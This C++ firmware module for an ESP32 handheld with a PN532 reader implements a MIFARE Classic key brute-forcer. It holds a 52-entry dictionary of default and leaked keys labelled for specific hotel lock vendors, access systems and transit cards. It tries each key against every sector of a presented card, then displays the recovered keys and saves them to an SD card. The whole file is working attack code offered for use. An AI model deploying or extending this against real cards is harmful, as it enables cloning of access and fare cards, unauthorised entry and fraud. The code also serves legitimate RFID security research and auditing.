// ===========================================================================
// HailCat RFIDBrute - split out of rfid_attacks.cpp (Stage 4).
// Body is verbatim, including the namespace wrapper.
#include "rfid/rfid_common.h"
#include <SPI.h>
#include <TFT_eSPI.h>
#include <Adafruit_PN532.h>
#include <SD.h>
#include "spi_manager.h"
#include "shared.h"
#include "touch_buttons.h"
#include "icon.h"
#include "utils.h"
#include "nosifer_font.h"

// ===========================================================================

#if CYD_HAS_PN532

// ═══════════════════════════════════════════════════════════════════════════
// RFID BRUTE FORCE — Try known keys against all sectors (dual-core)
// ═══════════════════════════════════════════════════════════════════════════

namespace RFIDBrute {

static bool exitRequested = false;

// Extended key dictionary — 50+ known default keys
static const uint8_t NUM_BRUTE_KEYS = 52;
static const uint8_t bruteKeys[NUM_BRUTE_KEYS][6] = {
    {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF},  // Factory default
    {0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5},  // MAD key A
    {0xB0, 0xB1, 0xB2, 0xB3, 0xB4, 0xB5},  // MAD key B
    {0xD3, 0xF7, 0xD3, 0xF7, 0xD3, 0xF7},  // NFC Forum
    {0x00, 0x00, 0x00, 0x00, 0x00, 0x00},  // Null key
    {0x4D, 0x3A, 0x99, 0xC3, 0x51, 0xDD},  // NDEF
    {0x1A, 0x98, 0x2C, 0x7E, 0x45, 0x9A},  // Hotel/access
    {0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF},  // Test key
    {0x71, 0x4C, 0x5C, 0x88, 0x6E, 0x97},  // Samsung/Gallagher
    {0x58, 0x7E, 0xE5, 0xF9, 0x35, 0x0F},  // Gallagher 2
    {0xA0, 0x47, 0x8C, 0xC3, 0x90, 0x91},  // Schlage
    {0x53, 0x3C, 0xB6, 0xC7, 0x23, 0xF6},  // HID iClass
    {0x8F, 0xD0, 0xA4, 0xF2, 0x56, 0xE9},  // Vingcard
    {0xFC, 0x00, 0x01, 0x87, 0x78, 0xF7},  // Saflok
    {0x50, 0x9D, 0x5F, 0xEC, 0xFB, 0x17},  // MIZIP
    {0x6A, 0x1D, 0x87, 0xB8, 0x04, 0x27},  // Onity
    {0x2A, 0x2C, 0x13, 0xCC, 0x24, 0x2A},  // Dormakaba
    {0xA2, 0x2A, 0xE1, 0x29, 0xC0, 0x13},  // Kaba
    {0x49, 0xFA, 0xE4, 0xE3, 0x84, 0x9F},  // ASSA ABLOY
    {0x38, 0xFC, 0xF3, 0x30, 0x72, 0xE0},  // Urmet
    {0x8B, 0x8D, 0xAE, 0x1E, 0xF9, 0x0F},  // Dormakaba 2
    {0x50, 0x93, 0x59, 0xF1, 0x31, 0xB1},  // Gym/fitness
    {0x6C, 0x26, 0x5F, 0x5A, 0x41, 0x4F},  // Vendotek
    {0x31, 0x4B, 0x49, 0x47, 0x49, 0x56},  // Moscow metro
    {0xA7, 0x3F, 0x5D, 0xC1, 0xD0, 0x2F},  // Social Moscow
    {0xE2, 0xB4, 0x53, 0xAF, 0x60, 0x5B},  // Troika
    {0x2A, 0x5D, 0x8B, 0x8E, 0x4E, 0x14},  // Beijing transit
    {0x96, 0xA3, 0x01, 0xAC, 0xE4, 0xBF},  // Shenzhen Tong
    {0x6B, 0x03, 0xD2, 0x79, 0xCB, 0x20},  // Bangkok BTS
    {0xFB, 0xDB, 0x2C, 0x56, 0x15, 0xD0},  // OV-chipkaart
    {0x23, 0x4A, 0xFB, 0xBC, 0xE5, 0xA7},  // Lisbon Viva
    {0x68, 0x6D, 0xBD, 0x53, 0xB0, 0x79},  // Istanbul
    {0x2B, 0x7F, 0x34, 0x6D, 0x06, 0xC2},  // Delhi Metro
    {0xE5, 0x62, 0x92, 0xD4, 0x39, 0x61},  // Warsaw transit
    {0xE1, 0x24, 0xC1, 0xA4, 0xB5, 0x2A},  // Oyster
    {0x09, 0x12, 0x5C, 0x96, 0x01, 0xE2},  // Clipper
    {0xFC, 0x25, 0x43, 0x76, 0x64, 0xA1},  // SL Stockholm
    {0x07, 0x38, 0x8E, 0x6E, 0xA6, 0xC6},  // Octopus
    {0x50, 0x83, 0x58, 0x6E, 0x4F, 0xA6},  // Suica
    {0x6F, 0x99, 0xC3, 0x20, 0xB3, 0xCA},  // T-Money
    {0xA6, 0x4F, 0x50, 0x82, 0x88, 0x6C},  // EZ-Link
    {0xE5, 0x25, 0x16, 0x44, 0xB7, 0xFD},  // myki
    {0x84, 0xC6, 0x95, 0x83, 0xE8, 0xBC},  // Navigo
    {0xFD, 0xBC, 0xE5, 0x24, 0x67, 0xA1},  // Campus card
    {0xD0, 0x05, 0xFD, 0x05, 0xD0, 0x05},  // Parking garage
    {0x48, 0xBB, 0xF9, 0xEE, 0x5E, 0x10},  // Ski pass
    {0x4A, 0x2D, 0xED, 0x3A, 0x17, 0xC8},  // Amusement park
    {0x55, 0x00, 0x55, 0x00, 0x55, 0x00},  // Common pattern
    {0x12, 0x34, 0x56, 0x78, 0x9A, 0xBC},  // Hex sequential
    {0xAB, 0xCD, 0xEF, 0x12, 0x34, 0x56},  // Hex sequential 2
    {0x01, 0x02, 0x03, 0x04, 0x05, 0x06},  // Counter key
    {0x11, 0x22, 0x33, 0x44, 0x55, 0x66},  // Repeated pairs
};

// Dual-core shared state
static volatile int bruteSector = 0;
static volatile int bruteKeyIdx = 0;
static volatile int foundCount = 0;
static volatile bool bruteRunning = false;
static volatile bool bruteDone = false;
static volatile bool frameReady = false;
static bool resultsShown = false;  // Prevents done handler from looping
static int scrollOffset = 0;      // Scroll offset for results display
static TaskHandle_t bruteTaskHandle = NULL;

static uint8_t bruteUid[7] = {0};
static uint8_t bruteUidLen = 0;
static int bruteTotalSectors = 0;

// Results: which key works for each sector
static uint8_t foundKeyA[MAX_SECTORS][6];
static uint8_t foundKeyB[MAX_SECTORS][6];
static bool hasKeyA[MAX_SECTORS];
static bool hasKeyB[MAX_SECTORS];

// Re-activate card after failed auth (MIFARE Classic enters HALT state on wrong key)
static bool reactivateCard() {
    uint8_t tmpUid[7];
    uint8_t tmpLen = 0;
    return nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, tmpUid, &tmpLen, 50);
}

// Core 0 brute force task
static void bruteForceTask(void* param) {
    uint8_t keyBuf[6];
    Serial.printf("[BRUTE] Task started on Core %d, sectors=%d, keys=%d\n",
                  xPortGetCoreID(), bruteTotalSectors, NUM_BRUTE_KEYS);

    for (int s = 0; s < bruteTotalSectors && bruteRunning; s++) {
        bruteSector = s;
        int firstBlock = s * BLOCKS_PER_SECTOR;
        Serial.printf("[BRUTE] Sector %d (block %d)\n", s, firstBlock);
        bool needReactivate = false;

        for (int k = 0; k < NUM_BRUTE_KEYS && bruteRunning; k++) {
            bruteKeyIdx = k;
            memcpy(keyBuf, bruteKeys[k], 6);

            // Re-activate card if previous auth failed (card HALTed)
            if (needReactivate) {
                if (!reactivateCard()) {
                    Serial.printf("[BRUTE] Card lost at S%d K%d — stopping\n", s, k);
                    bruteRunning = false;
                    break;
                }
                needReactivate = false;
            }

            // Try Key A
            if (!hasKeyA[s]) {
                if (nfc.mifareclassic_AuthenticateBlock(bruteUid, bruteUidLen, firstBlock, 0, keyBuf)) {
                    memcpy(foundKeyA[s], bruteKeys[k], 6);
                    hasKeyA[s] = true;
                    foundCount++;
                    frameReady = true;
                    Serial.printf("[BRUTE] S%d KeyA FOUND: %02X%02X%02X%02X%02X%02X\n",
                                  s, keyBuf[0], keyBuf[1], keyBuf[2], keyBuf[3], keyBuf[4], keyBuf[5]);
                    needReactivate = true; // Auth changes card state, re-activate for next attempt
                } else {
                    needReactivate = true; // Failed auth → card HALTed
                }
            }

            // Try Key B (re-activate first if Key A attempt changed card state)
            if (!hasKeyB[s]) {
                if (needReactivate) {
                    if (!reactivateCard()) {
                        Serial.printf("[BRUTE] Card lost at S%d K%d KeyB — stopping\n", s, k);
                        bruteRunning = false;
                        break;
                    }
                    needReactivate = false;
                }
                if (nfc.mifareclassic_AuthenticateBlock(bruteUid, bruteUidLen, firstBlock, 1, keyBuf)) {
                    memcpy(foundKeyB[s], bruteKeys[k], 6);
                    hasKeyB[s] = true;
                    foundCount++;
                    frameReady = true;
                    Serial.printf("[BRUTE] S%d KeyB FOUND: %02X%02X%02X%02X%02X%02X\n",
                                  s, keyBuf[0], keyBuf[1], keyBuf[2], keyBuf[3], keyBuf[4], keyBuf[5]);
                    needReactivate = true;
                } else {
                    needReactivate = true;
                }
            }

            // Both found for this sector, move on
            if (hasKeyA[s] && hasKeyB[s]) break;

            // Yield every 4 keys to prevent Core 0 watchdog timeout
            if (k % 4 == 3) delay(1);
        }
    }

    Serial.printf("[BRUTE] Task done — found %d keys\n", foundCount);
    bruteDone = true;
    bruteRunning = false;
    // Only delete task if running as a FreeRTOS task (not called inline)
    if (bruteTaskHandle) {
        bruteTaskHandle = NULL;
        vTaskDelete(NULL);
    }
}

static void saveKeysToSD() {
    spiDeselect();
    delay(10);

    if (!spiSelectSD()) return;

    bool sdOk = SD.begin(SD_CS);
    if (!sdOk) {
        SPI.begin(18, 19, 23, SD_CS);
        sdOk = SD.begin(SD_CS, SPI, 4000000);
    }
    if (!sdOk) return;
    if (!SD.exists("/rfid")) {
        SD.mkdir("/rfid");
    }

    char filename[50];
    snprintf(filename, sizeof(filename), "/rfid/KEYS_");
    int pos = strlen(filename);
    for (int i = 0; i < bruteUidLen; i++) {
        pos += snprintf(filename + pos, sizeof(filename) - pos, "%02X", bruteUid[i]);
    }
    snprintf(filename + pos, sizeof(filename) - pos, ".txt");

    File f = SD.open(filename, FILE_WRITE);
    if (!f) {
        spiDeselect();
        return;
    }

    f.printf("UID: ");
    for (int i = 0; i < bruteUidLen; i++) {
        if (i > 0) f.print(" ");
        f.printf("%02X", bruteUid[i]);
    }
    f.println();
    f.println();

    for (int s = 0; s < bruteTotalSectors; s++) {
        f.printf("Sector %02d: ", s);
        if (hasKeyA[s]) {
            f.print("KeyA=");
            for (int i = 0; i < 6; i++) f.printf("%02X", foundKeyA[s][i]);
        } else {
            f.print("KeyA=??????");
        }
        f.print("  ");
        if (hasKeyB[s]) {
            f.print("KeyB=");
            for (int i = 0; i < 6; i++) f.printf("%02X", foundKeyB[s][i]);
        } else {
            f.print("KeyB=??????");
        }
        f.println();
    }

    f.close();
    SD.end();
    spiDeselect();

    Serial.printf("[RFID] Keys saved to %s\n", filename);
}

// Y positions for Brute layout (scaled for 2.8"/3.5")
#define BRT_TITLE_Y      SCALE_Y(55)
#define BRT_SEP_Y        SCALE_Y(68)
#define BRT_INFO_Y       SCALE_Y(76)
#define BRT_PROGRESS_Y   SCALE_Y(108)
#define BRT_BAR_Y        SCALE_Y(128)
#define BRT_BAR_H        SCALE_H(12)
#define BRT_RESULTS_Y    SCALE_Y(150)
#define BRT_DATA_Y       (BRT_RESULTS_Y + 14)

static void drawBrutePage() {
    int maxVisible = (SCROLL_BAR_Y - BRT_DATA_Y) / SCROLL_ROW_H;
    tft.fillRect(0, BRT_DATA_Y, SCREEN_WIDTH, SCROLL_BAR_Y - BRT_DATA_Y, TFT_BLACK);
    tft.setTextSize(TEXT_SIZE_BODY);
    int ry = BRT_DATA_Y;
    for (int i = 0; i < maxVisible && (scrollOffset + i) < bruteTotalSectors; i++) {
        int s = scrollOffset + i;
        float sRatio = (float)s / (float)bruteTotalSectors;
        tft.setTextColor(rfidGradientColor(sRatio), TFT_BLACK);
        tft.setCursor(2, ry);
        tft.printf("S%02d ", s);
        if (hasKeyA[s]) {
            tft.setTextColor(HALEHOUND_GREEN, TFT_BLACK);
            tft.print("A:");
            for (int j = 0; j < 6; j++) tft.printf("%02X", foundKeyA[s][j]);
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.print("A:------------");
        }
        tft.print(" ");
        if (hasKeyB[s]) {
            tft.setTextColor(HALEHOUND_GREEN, TFT_BLACK);
            tft.print("B:");
            for (int j = 0; j < 6; j++) tft.printf("%02X", foundKeyB[s][j]);
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.print("B:------------");
        }
        ry += SCROLL_ROW_H;
    }
    drawScrollBar(scrollOffset, bruteTotalSectors, maxVisible);
}

void setup() {
    exitRequested = false;
    bruteDone = false;
    bruteRunning = false;
    resultsShown = false;
    scrollOffset = 0;
    foundCount = 0;
    bruteSector = 0;
    bruteKeyIdx = 0;
    memset(hasKeyA, 0, sizeof(hasKeyA));
    memset(hasKeyB, 0, sizeof(hasKeyB));

    tft.fillScreen(TFT_BLACK);
    drawRFIDIconBar("Key Brute Force");
    drawRFIDTitle(BRT_TITLE_Y, "KEY BRUTE");
    drawRFIDSeparator(BRT_SEP_Y);

    tft.setTextSize(TEXT_SIZE_BODY);

    if (!pn532Init()) {
        drawCenteredRFID(BRT_INFO_Y, "PN532 NOT FOUND!", HALEHOUND_HOTPINK);
        drawCenteredRFID(BRT_INFO_Y + 18, "Tap BACK to exit", HALEHOUND_GUNMETAL);
        return;
    }

    drawCenteredRFID(BRT_INFO_Y + 6, "Hold MIFARE card to reader", HALEHOUND_MAGENTA);
    drawCenteredRFID(BRT_INFO_Y + 22, "52 keys x 16 sectors", HALEHOUND_GUNMETAL);
}

void loop() {
    if (exitRequested) {
        bruteRunning = false;
        return;
    }

    if (!bruteRunning && !bruteDone) {
        // Wait for card
        uint8_t uid[7] = {0};
        uint8_t uidLen = 0;
        bool detected = false;
        uint8_t sak = 0;
#if RFID_DEMO_MODE
        static unsigned long bruteDemoStart = 0;
        if (bruteDemoStart == 0) bruteDemoStart = millis();
        if (millis() - bruteDemoStart > 2000) {
            uid[0] = 0xBE; uid[1] = 0xEF; uid[2] = 0xCA; uid[3] = 0xFE;
            uidLen = 4;
            sak = 0x08; // Classic 1K
            detected = true;
            bruteDemoStart = 0;
        }
#else
        if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 100)) {
            sak = getLastSAK();
            detected = true;
        }
#endif
        if (detected) {
            memcpy(bruteUid, uid, uidLen);
            bruteUidLen = uidLen;

            Serial.printf("[BRUTE] Card detected! UID=");
            for (int i = 0; i < uidLen; i++) Serial.printf("%02X", uid[i]);
            Serial.printf(" SAK=0x%02X uidLen=%d\n", sak, uidLen);
            Serial.printf("[BRUTE] Free heap: %d, largest block: %d\n",
                          ESP.getFreeHeap(), ESP.getMaxAllocHeap());

            if (!isMifareClassic(sak)) {
                clearContentArea();
                drawRFIDTitle(BRT_TITLE_Y, "KEY BRUTE");
                drawRFIDSeparator(BRT_SEP_Y);
                drawCenteredRFID(BRT_INFO_Y, "Not MIFARE Classic!", HALEHOUND_HOTPINK);
                bruteDone = true;
                return;
            }

            bruteTotalSectors = getSectorCount(sak);
            if (bruteTotalSectors > MAX_SECTORS) bruteTotalSectors = MAX_SECTORS;

            drawCardFlash();
            clearContentArea();
            drawRFIDTitle(BRT_TITLE_Y, "KEY BRUTE");
            drawRFIDSeparator(BRT_SEP_Y);

            tft.setTextSize(TEXT_SIZE_BODY);
            tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
            tft.setCursor(10, BRT_INFO_Y);
            tft.print("UID: ");
            for (int i = 0; i < bruteUidLen; i++) tft.printf("%02X", bruteUid[i]);

            tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
            tft.setCursor(10, BRT_INFO_Y + 14);
            tft.printf("Testing %d keys x %d sectors", NUM_BRUTE_KEYS, bruteTotalSectors);

            bruteRunning = true;
            frameReady = false;

#if RFID_DEMO_MODE
            // Demo: don't launch real task — simulate progress in loop()
#else
            Serial.println("[BRUTE] Running brute force inline (Core 1)...");
            // Run brute force INLINE on Core 1 — no dual-core task
            // This blocks the display during execution but eliminates SPI conflicts
            bruteForceTask(NULL);
            Serial.println("[BRUTE] Inline brute force returned");
#endif
        }
        return;
    }

#if RFID_DEMO_MODE
    // Demo: simulate brute force progress — advance sector/key each frame
    if (bruteRunning && !bruteDone) {
        static unsigned long lastBruteDemo = 0;
        if (millis() - lastBruteDemo > 40) { // ~25 FPS animation
            lastBruteDemo = millis();
            bruteKeyIdx += 3; // Skip ahead for speed
            if (bruteKeyIdx >= NUM_BRUTE_KEYS) {
                bruteKeyIdx = 0;
                // "Find" a key for this sector (demo)
                if (!hasKeyA[bruteSector]) {
                    memcpy(foundKeyA[bruteSector], bruteKeys[bruteSector % NUM_BRUTE_KEYS], 6);
                    hasKeyA[bruteSector] = true;
                    foundCount++;
                }
                bruteSector++;
                if (bruteSector >= bruteTotalSectors) {
                    bruteDone = true;
                    bruteRunning = false;
                }
            }
            frameReady = true;
        }
    }
#endif

    // Results screen — handle scroll and wait for BACK
    if (resultsShown) {
        int maxVisible = (SCROLL_BAR_Y - BRT_DATA_Y) / SCROLL_ROW_H;
        if (handleScrollTouch(scrollOffset, bruteTotalSectors, maxVisible)) {
            drawBrutePage();
        }
        delay(30);
        return;
    }

    // Results display — runs once when brute force completes
    if (bruteDone && !resultsShown) {
        resultsShown = true;
        scrollOffset = 0;

        // Fill progress bar to 100%
        int barW = SCREEN_WIDTH - 40;
        drawGradientBar(20, BRT_BAR_Y, barW, BRT_BAR_H, barW);

        // Update progress text to final status
        tft.fillRect(10, BRT_PROGRESS_Y, SCREEN_WIDTH - 20, 28, TFT_BLACK);
        tft.setTextSize(TEXT_SIZE_BODY);
        tft.setTextColor(HALEHOUND_GREEN, TFT_BLACK);
        tft.setCursor(10, BRT_PROGRESS_Y);
        tft.printf("Done! %d keys found", foundCount);

        // Results section header
        tft.fillRect(0, BRT_RESULTS_Y - 4, SCREEN_WIDTH, SCREEN_HEIGHT - BRT_RESULTS_Y + 4, TFT_BLACK);
        drawRFIDSeparator(BRT_RESULTS_Y - 4);
        drawCenteredRFID(BRT_RESULTS_Y, "BRUTE FORCE COMPLETE", HALEHOUND_GREEN);

        // Draw first page of sector results
        drawBrutePage();

#if !RFID_DEMO_MODE
        saveKeysToSD();
        delay(50);
        pn532Cleanup();
#endif

        Serial.printf("[BRUTE] Complete — %d keys found. Waiting for user.\n", foundCount);
        return;
    }

    // Progress display — only visible in demo mode or if using Core 0 task
    if (bruteRunning) {
        tft.fillRect(10, BRT_PROGRESS_Y, SCREEN_WIDTH - 20, 14, TFT_BLACK);
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(10, BRT_PROGRESS_Y);
        tft.printf("Sector: %d/%d  Key: %d/%d", bruteSector + 1, bruteTotalSectors, bruteKeyIdx + 1, NUM_BRUTE_KEYS);

        tft.fillRect(10, BRT_PROGRESS_Y + 14, SCREEN_WIDTH - 20, 12, TFT_BLACK);
        tft.setTextColor(foundCount > 0 ? rfidPulseColor(millis()) : HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(10, BRT_PROGRESS_Y + 14);
        tft.printf("Found: %d keys", foundCount);

        int barW = SCREEN_WIDTH - 40;
        int totalWork = bruteTotalSectors * NUM_BRUTE_KEYS;
        int currentWork = bruteSector * NUM_BRUTE_KEYS + bruteKeyIdx;
        int fillW = totalWork > 0 ? (currentWork * barW) / totalWork : 0;
        drawGradientBar(20, BRT_BAR_Y, barW, BRT_BAR_H, fillW);

        frameReady = false;
    }
}

void cleanup() {
    bruteRunning = false;
    if (bruteTaskHandle) {
        // Wait for task to exit cleanly
        for (int i = 0; i < 50; i++) {
            if (!bruteTaskHandle) break;
            delay(10);
        }
        bruteTaskHandle = NULL;
    }
    pn532Cleanup();
    exitRequested = false;
}

bool isExitRequested() {
    return exitRequested;
}

} // namespace RFIDBrute

#endif // CYD_HAS_PN532
